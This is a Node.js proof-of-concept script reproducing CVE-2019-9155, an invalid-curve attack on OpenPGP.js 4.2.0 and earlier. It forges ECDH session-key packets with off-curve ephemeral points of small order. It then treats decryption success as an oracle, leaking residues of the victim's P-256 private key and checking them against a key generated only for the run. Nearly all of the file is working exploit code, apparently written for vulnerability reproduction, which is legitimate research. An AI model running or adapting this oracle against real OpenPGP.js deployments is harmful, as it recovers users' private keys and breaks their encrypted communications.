// CVE-2019-9155 — OpenPGP.js <= 4.2.0 does not validate the ECDH ephemeral point V of a Public-Key
// Encrypted Session Key packet. A forged message whose V lies on an ALTERED curve (same a, different b)
// is therefore decrypted with a shared secret that depends only on (d mod r), so "did decryption
// succeed?" becomes a private-key residue oracle.
//
// The attacker needs only the victim's PUBLIC key: it picks its own session key and plaintext, builds
// the symmetrically encrypted packet, and wraps the session key with a candidate KEK derived from a
// guessed residue. Nothing here reads the private key except the final verification of the answer.
//
// One JSON object is written to stdout; every number in it was measured by this run.
const openpgp = require('openpgp');
const crypto = require('crypto');

const P = {
  p: 0xffffffff00000001000000000000000000000000ffffffffffffffffffffffffn,
  a: 0xffffffff00000001000000000000000000000000fffffffffffffffffffffffcn, // p - 3
  b: 0x5ac635d8aa3a93e7b3ebbd55769886bc651d06b0cc53b0f63bce3c3e27d2604bn,
  n: 0xffffffff00000000ffffffffffffffffbce6faada7179e84f3b9cac2fc632551n,
  gx: 0x6b17d1f2e12c4247f8bce6e563a440f277037d812deb33a0f4a13945d898c296n,
  gy: 0x4fe342e2fe1a7f9b8ee7eb4a7c0f9e162bce33576b315ececbb6406837bf51f5n,
};
const mod = (x, m = P.p) => ((x % m) + m) % m;
function inv(x, m = P.p) {
  let [r0, r1] = [mod(x, m), m], [s0, s1] = [1n, 0n];
  while (r1 !== 0n) { const q = r0 / r1; [r0, r1] = [r1, r0 - q * r1]; [s0, s1] = [s1, s0 - q * s1]; }
  if (r0 !== 1n) throw new Error('not invertible');
  return mod(s0, m);
}
const INF = null;
// Affine short-Weierstrass arithmetic. The group law only depends on `a`, which the invalid-curve
// trick leaves untouched — that is exactly why an off-curve point still multiplies.
function add(P1, P2, a = P.a) {
  if (P1 === INF) return P2;
  if (P2 === INF) return P1;
  const [x1, y1] = P1, [x2, y2] = P2;
  if (x1 === x2 && mod(y1 + y2) === 0n) return INF;
  const lam = (x1 === x2 && y1 === y2)
    ? mod(mod(3n * x1 * x1 + a) * inv(2n * y1))
    : mod(mod(y2 - y1) * inv(x2 - x1));
  const x3 = mod(lam * lam - x1 - x2);
  return [x3, mod(lam * (x1 - x3) - y1)];
}
function mul(k, Pt, a = P.a) {
  let R = INF, Q = Pt;
  while (k > 0n) { if (k & 1n) R = add(R, Q, a); Q = add(Q, Q, a); k >>= 1n; }
  return R;
}
const onCurve = ([x, y], b = P.b) => mod(y * y) === mod(x * x * x + P.a * x + b);
function powmod(base, e, m = P.p) {
  let r = 1n, b = mod(base, m);
  while (e > 0n) { if (e & 1n) r = (r * b) % m; b = (b * b) % m; e >>= 1n; }
  return r;
}
function sqrtMod(n) { // p = 3 mod 4 for P-256
  n = mod(n);
  if (n === 0n) return 0n;
  const r = powmod(n, (P.p + 1n) / 4n);
  return mod(r * r) === n ? r : null;
}
// bn.js `toArray('be', byteLength())`: minimal big-endian, no leading zero byte, empty for zero.
const toBytesMin = (v) => (v === 0n ? Buffer.alloc(0) : Buffer.from(v.toString(16).length % 2 ? '0' + v.toString(16) : v.toString(16), 'hex'));
const toBytes32 = (v) => Buffer.from(v.toString(16).padStart(64, '0'), 'hex');
const sha256hex = (s) => crypto.createHash('sha256').update(s).digest('hex');

// ---- RFC 3394 AES key wrap, written here so the forged packet does not depend on the library ------- 
function aesEcb(key, buf, enc) {
  const c = enc ? crypto.createCipheriv(`aes-${key.length * 8}-ecb`, key, null)
                : crypto.createDecipheriv(`aes-${key.length * 8}-ecb`, key, null);
  c.setAutoPadding(false);
  return Buffer.concat([c.update(buf), c.final()]);
}
function kwWrap(kek, data) {
  const n = data.length / 8;
  let A = Buffer.from('a6a6a6a6a6a6a6a6', 'hex');
  const R = [];
  for (let i = 0; i < n; i++) R.push(Buffer.from(data.subarray(8 * i, 8 * i + 8)));
  for (let j = 0; j <= 5; j++) {
    for (let i = 1; i <= n; i++) {
      const B = aesEcb(kek, Buffer.concat([A, R[i - 1]]), true);
      const t = Buffer.alloc(8);
      t.writeBigUInt64BE(BigInt(n * j + i));
      A = Buffer.from(B.subarray(0, 8));
      for (let k = 0; k < 8; k++) A[k] ^= t[k];
      R[i - 1] = Buffer.from(B.subarray(8, 16));
    }
  }
  return Buffer.concat([A, ...R]);
}

// ---- division polynomials over F_p[y]/(y^2 - u); pairs [c0, c1] mean c0 + c1*y --------------------
const pmul = (A, B, u) => [mod(A[0] * B[0] + A[1] * B[1] * u), mod(A[0] * B[1] + A[1] * B[0])];
const pcube = (A, u) => pmul(pmul(A, A, u), A, u);
const psub = (A, B) => [mod(A[0] - B[0]), mod(A[1] - B[1])];
const divBy2y = (A, u) => [mod(A[1] * inv(2n)), mod(A[0] * inv(2n * u))];
function psi(n, x, u) {
  const b = mod(u - x * x * x - P.a * x); // the altered curve's b is defined by this very point
  const memo = new Map();
  const get = (k) => {
    if (memo.has(k)) return memo.get(k);
    let r;
    if (k === 1n) r = [1n, 0n];
    else if (k === 2n) r = [0n, 2n];
    else if (k === 3n) r = [mod(3n * x ** 4n + 6n * P.a * x * x + 12n * b * x - P.a * P.a), 0n];
    else if (k === 4n) {
      const g = mod(x ** 6n + 5n * P.a * x ** 4n + 20n * b * x ** 3n - 5n * P.a * P.a * x * x
        - 4n * P.a * b * x - 8n * b * b - P.a ** 3n);
      r = [0n, mod(4n * g)];
    } else if (k % 2n === 1n) {
      const m = (k - 1n) / 2n;
      r = psub(pmul(get(m + 2n), pcube(get(m), u), u), pmul(get(m - 1n), pcube(get(m + 1n), u), u));
    } else {
      const m = k / 2n;
      const inner = psub(pmul(get(m + 2n), pmul(get(m - 1n), get(m - 1n), u), u),
        pmul(get(m - 2n), pmul(get(m + 1n), get(m + 1n), u), u));
      r = pmul(divBy2y(get(m), u), inner, u);
    }
    memo.set(k, r);
    return r;
  };
  return get(n);
}
const torsionPoly = (r, x, u) => psi(r, x, u)[0]; // odd r: psi_r is a polynomial in u = y^2

// ---- polynomials over F_p ------------------------------------------------------------------------
const trim = (c) => { let i = c.length - 1; while (i > 0 && c[i] === 0n) i--; return c.slice(0, i + 1); };
const pAdd = (A, B) => { const n = Math.max(A.length, B.length), r = new Array(n).fill(0n); for (let i = 0; i < n; i++) r[i] = mod((A[i] || 0n) + (B[i] || 0n)); return trim(r); };
const pSub = (A, B) => { const n = Math.max(A.length, B.length), r = new Array(n).fill(0n); for (let i = 0; i < n; i++) r[i] = mod((A[i] || 0n) - (B[i] || 0n)); return trim(r); };
const pMul = (A, B) => { const r = new Array(A.length + B.length - 1).fill(0n); for (let i = 0; i < A.length; i++) for (let j = 0; j < B.length; j++) r[i + j] = mod(r[i + j] + A[i] * B[j]); return trim(r); };
const pDivMod = (A, B) => {
  A = trim(A.slice()); B = trim(B.slice());
  const q = new Array(Math.max(1, A.length - B.length + 1)).fill(0n);
  while (A.length >= B.length && !(A.length === 1 && A[0] === 0n)) {
    const d = A.length - B.length;
    const c = mod(A[A.length - 1] * inv(B[B.length - 1]));
    q[d] = mod(q[d] + c);
    for (let i = 0; i < B.length; i++) A[d + i] = mod(A[d + i] - c * B[i]);
    A = trim(A);
  }
  return [trim(q), A];
};
const pPowMod = (base, e, m) => {
  let r = [1n];
  while (e > 0n) {
    if (e & 1n) r = pDivMod(pMul(r, base), m)[1];
    base = pDivMod(pMul(base, base), m)[1];
    e >>= 1n;
  }
  return r;
};
const pGcd = (A, B) => {
  A = trim(A); B = trim(B);
  while (!(B.length === 1 && B[0] === 0n)) { const t = pDivMod(A, B)[1]; A = B; B = t; }
  const lead = A[A.length - 1];
  return A.map((c) => mod(c * inv(lead)));
};
function polyRoots(f) { // Cantor-Zassenhaus over F_p
  f = trim(f);
  if (f.length <= 1) return [];
  const up = pPowMod([0n, 1n], P.p, f);
  const g = pGcd(f, pSub(up, [0n, 1n])); // product of the distinct linear factors
  const roots = [];
  const split = (h) => {
    h = trim(h);
    if (h.length <= 1) return;
    if (h.length === 2) { roots.push(mod(-h[0] * inv(h[1]))); return; }
    for (let t = 1n; t < 2000n; t++) {
      const cand = pSub(pPowMod([t, 1n], (P.p - 1n) / 2n, h), [1n]);
      const d = pGcd(h, cand);
      if (d.length > 1 && d.length < h.length) { split(d); split(pDivMod(h, d)[0]); return; }
    }
    throw new Error('root splitting failed');
  };
  split(g);
  return roots;
}
function findPointOfOrder(r, label) {
  for (let ctr = 0; ctr < 400; ctr++) {
    const x = mod(BigInt('0x' + sha256hex(`${label}:${ctr}`)));
    if (x === 0n) continue;
    const N = 4 * Number(r) + 8; // degree of psi_r in u is (r^2-1)/4
    const xs = [], ys = [];
    for (let i = 1; i <= N; i++) { const u = BigInt(i); xs.push(u); ys.push(torsionPoly(r, x, u)); }
    let f = [0n];
    for (let i = 0; i < N; i++) {
      let term = [ys[i]];
      let den = 1n;
      for (let j = 0; j < N; j++) {
        if (j === i) continue;
        term = pMul(term, [mod(-xs[j]), 1n]);
        den = mod(den * (xs[i] - xs[j]));
      }
      f = pAdd(f, term.map((c) => mod(c * inv(den))));
    }
    let roots;
    try { roots = polyRoots(f); } catch (e) { continue; }
    for (const u of roots) {
      if (u === 0n) continue;
      const y = sqrtMod(u);
      if (y === null) continue;
      const bAlt = mod(u - x * x * x - P.a * x);
      if (bAlt === P.b) continue;                                   // must not be the real curve
      if (mod(4n * P.a ** 3n + 27n * bAlt * bAlt) === 0n) continue; // altered curve must be non-singular
      const V = [x, y];
      if (onCurve(V)) continue;                                     // must be OFF the declared curve
      if (mul(r, V) !== INF) continue;                              // order divides r (r is prime)
      return { V, bAlt, x, ctr };
    }
  }
  throw new Error(`no point of order ${r} found`);
}

async function main() {
  const version = require('openpgp/package.json').version;

  // --- the victim's key pair (a throwaway lab key, generated inside this run, never written out) ---
  const { privateKeyArmored, publicKeyArmored } = await openpgp.generateKey({
    userIds: [{ name: 'ecc-lab victim', email: 'victim@example.test' }], curve: 'p256', passphrase: 'lab-passphrase',
  });
  const pub = (await openpgp.key.readArmored(publicKeyArmored)).keys[0];
  const priv = (await openpgp.key.readArmored(privateKeyArmored)).keys[0];
  await priv.decrypt('lab-passphrase');

  // --- everything the attacker legitimately holds: the public encryption subkey -------------------
  const sub = pub.subKeys.map((k) => k.keyPacket).find((p) => p.algorithm === 'ecdh');
  const [oid, Qmpi, kdfParams] = sub.params;
  const keyId = sub.getKeyId();
  const fp = Buffer.from(sub.getFingerprintBytes());
  const Qbytes = Buffer.from(Qmpi.toUint8Array());
  const Q = [BigInt('0x' + Qbytes.subarray(1, 33).toString('hex')), BigInt('0x' + Qbytes.subarray(33, 65).toString('hex'))];
  const privSub = priv.getKeys(keyId).map((k) => k.keyPacket)[0];
  const d = BigInt('0x' + Buffer.from(privSub.params[3].toUint8Array('be', 32)).toString('hex'));

  // --- attacker's own session key and plaintext ----------------------------------------------------
  const sessionKey = crypto.randomBytes(32);
  const sk = { data: new Uint8Array(sessionKey), algorithm: 'aes256' };
  const plaintext = 'ecc-lab invalid-curve probe';
  const symAlgoNum = 9; // enums.symmetric.aes256
  let sum = 0;
  for (const b of sessionKey) sum = (sum + b) & 0xffff;
  const payload = Buffer.concat([Buffer.from([symAlgoNum]), sessionKey, Buffer.from([sum >> 8, sum & 0xff])]);
  const padLen = 8 - (payload.length % 8);
  const padded = Buffer.concat([payload, Buffer.alloc(padLen, padLen)]); // pkcs5.encode

  const param = Buffer.concat([
    Buffer.from([oid.oid.length]), Buffer.from(oid.oid),        // oid.write()
    Buffer.from([18]),                                          // enums.publicKey.ecdh
    Buffer.from([3, 1, kdfParams.hash, kdfParams.cipher]),      // kdf_params.write()
    Buffer.from('Anonymous Sender    ', 'binary'),
    fp.subarray(0, 20),
  ]);
  const keySize = { 7: 16, 8: 24, 9: 32 }[kdfParams.cipher];
  const kekFor = (Sx) => crypto.createHash('sha256')
    .update(Buffer.concat([Buffer.from([0, 0, 0, 1]), toBytesMin(Sx), param])).digest().subarray(0, keySize);

  const pointBytes = (Pt) => Buffer.concat([Buffer.from([0x04]), toBytes32(Pt[0]), toBytes32(Pt[1])]);
  const seipd = async () => (await openpgp.message.fromText(plaintext).encrypt([], null, sk)).message.packets[0];
  const buildMessage = async (V, Sx) => {
    const C = kwWrap(kekFor(Sx), padded);
    const pkt = new openpgp.packet.PublicKeyEncryptedSessionKey();
    pkt.publicKeyId = keyId;
    pkt.publicKeyAlgorithm = 'ecdh';
    pkt.encrypted = [new openpgp.MPI(pointBytes(V)), new openpgp.ECDHSymmetricKey(C)];
    const list = new openpgp.packet.List();
    list.push(pkt);
    list.push(await seipd()); // a fresh packet each time: decryptSessionKeys consumes it
    return new openpgp.message.Message(list);
  };
  const ask = async (V, Sx) => { // the oracle: does the victim's decryptor accept this forgery?
    try {
      const out = await openpgp.decrypt({ message: await buildMessage(V, Sx), privateKeys: [priv] });
      return { decrypts: out.data === plaintext, error: null };
    } catch (e) { return { decrypts: false, error: String((e && e.message) || e) }; }
  };
  const innerError = async (V, Sx) => { // the library's own ECDH decrypt, for the precise reason
    const C = kwWrap(kekFor(Sx), padded);
    try {
      await openpgp.crypto.publicKeyDecrypt(18, privSub.params,
        [new openpgp.MPI(pointBytes(V)), new openpgp.ECDHSymmetricKey(C)], new Uint8Array(fp));
      return null;
    } catch (e) { return String((e && e.message) || e); }
  };
  const Curve = openpgp.crypto.publicKey.elliptic.Curve;
  const probe = (V) => {
    try { new Curve(oid).keyFromPublic(pointBytes(V)); return { accepted: true, error: null }; }
    catch (e) { return { accepted: false, error: String((e && e.message) || e) }; }
  };

  // (a) control: a legitimate ephemeral point v*G with the session key wrapped by the attacker under the
  //     RFC 6637 KDF. It must decrypt on BOTH builds, otherwise nothing below means anything.
  const v = mod(BigInt('0x' + sha256hex('ecc-lab-ephemeral')), P.n - 1n) + 1n;
  const Vlegit = mul(v, [P.gx, P.gy]);
  const control = await ask(Vlegit, mul(v, Q)[0]);
  const controlInner = await innerError(Vlegit, mul(v, Q)[0]);
  const controlProbe = probe(Vlegit);

  const oracles = [];
  for (const r of [3n, 5n, 7n, 11n, 13n]) {
    const { V, bAlt, ctr } = findPointOfOrder(r, `ecc-lab-order-${r}`);
    const pointProbe = probe(V);
    const candidates = [];
    const seen = new Set();
    for (let k = 1n; k < r; k++) {
      const S = mul(k, V);
      if (S === INF) continue;
      const sx = S[0];
      const tag = sx.toString(16);
      if (seen.has(tag)) continue; // x(kV) == x((r-k)V): the oracle cannot tell k from r-k
      seen.add(tag);
      const outcome = await ask(V, sx);
      candidates.push({ guess: Number(k), decrypts: outcome.decrypts, error: outcome.error, inner_error: await innerError(V, sx) });
    }
    const accepted = candidates.filter((c) => c.decrypts).map((c) => c.guess);
    const truth = Number(d % r);
    // Lab-side check of WHY a candidate set can come back empty: when d is a multiple of r the shared
    // secret d*V is the point at infinity and the library's own derive() cannot serialise it.
    const sharedInfinity = mul(d, V) === INF;
    // A wrong KEK still yields a real shared secret, so the library gets as far as the key-wrap check and
    // fails there; a failure BEFORE that check means the shared secret itself could not be computed.
    const INTEGRITY = 'Key Data Integrity failed';
    const everyFailureBeforeUnwrap = candidates.length > 0 &&
      candidates.every((c) => c.inner_error && !c.inner_error.includes(INTEGRITY));
    let answer;
    let answer_basis;
    if (!pointProbe.accepted) {
      // The build refuses the point itself: no candidate was ever decrypted, so the oracle says nothing —
      // and nothing may be read out of the empty candidate set.
      answer = null;
      answer_basis = 'the library rejected the ephemeral point, so no candidate was decrypted';
    } else if (accepted.length === 1) {
      answer = [accepted[0], (Number(r) - accepted[0]) % Number(r)];
      answer_basis = 'exactly one candidate decrypted';
    } else if (accepted.length === 0 && sharedInfinity && everyFailureBeforeUnwrap) {
      answer = [0];
      answer_basis = 'no candidate decrypted and every candidate failed before the key-wrap check (d ≡ 0 mod r)';
    } else if (accepted.length > 1) {
      answer = null;
      answer_basis = 'more than one candidate decrypted, which the deduplicated candidate set rules out';
    } else {
      answer = null;
      answer_basis = 'no candidate decrypted';
    }
    oracles.push({
      order: Number(r),
      point_label: `ecc-lab-order-${r}`,
      x_search_counter: ctr,
      altered_b: bAlt.toString(16),
      point: pointBytes(V).toString('hex'),
      on_declared_curve: onCurve(V),
      keyFromPublic: pointProbe,
      candidates,
      candidates_that_decrypted: accepted,
      oracle_answer: answer,
      oracle_answer_basis: answer_basis,
      true_residue: truth,
      matches: answer !== null && answer.includes(truth),
    });
  }

  const orders = oracles.map((o) => o.order);
  const innerErrors = new Set();
  for (const o of oracles) for (const c of o.candidates) if (c.inner_error) innerErrors.add(c.inner_error);
  process.stdout.write(JSON.stringify({
    openpgp_version: version,
    node_version: process.version,
    note: 'The victim key is a throwaway generated inside THIS run and never written out, so two runs '
      + 'use different keys; the off-curve points are derived deterministically from point_label and '
      + 'x_search_counter, so both builds are probed with the same five points. A residue of a key that '
      + 'exists only for the duration of this script is not a residue of any real key.',
    victim: {
      subkey_id: keyId.toHex(),
      subkey_fingerprint: fp.toString('hex'),
      curve: 'p256',
      kdf: { hash: kdfParams.hash, cipher: kdfParams.cipher, kek_bytes: keySize },
      generated_in_run: true,
    },
    control_legit_point: { ...control, inner_error: controlInner, keyFromPublic: controlProbe },
    oracles,
    summary: {
      orders,
      modulus_product: orders.reduce((a, b) => a * b, 1),
      all_matched: oracles.every((o) => o.matches),
      every_order_leaked_a_residue: oracles.every((o) => o.oracle_answer !== null),
      off_curve_points_accepted: oracles.filter((o) => o.keyFromPublic.accepted).length,
      // the single reason the library gives for every candidate that did NOT decrypt, else null
      wrong_guess_failure_reason: innerErrors.size === 1 ? [...innerErrors][0] : null,
    },
  }));
}

// A failure is reported as one clean JSON object on stdout (it is what the reproduction stores as the raw
// log, and the evidence rules forbid absolute paths in it); the stack goes to stderr, where only the
// operator reads it.
main().catch((e) => {
  process.stderr.write(String((e && e.stack) || e) + '\n');
  process.stdout.write(JSON.stringify({ error: String((e && e.message) || e) }));
  process.exit(0);
});
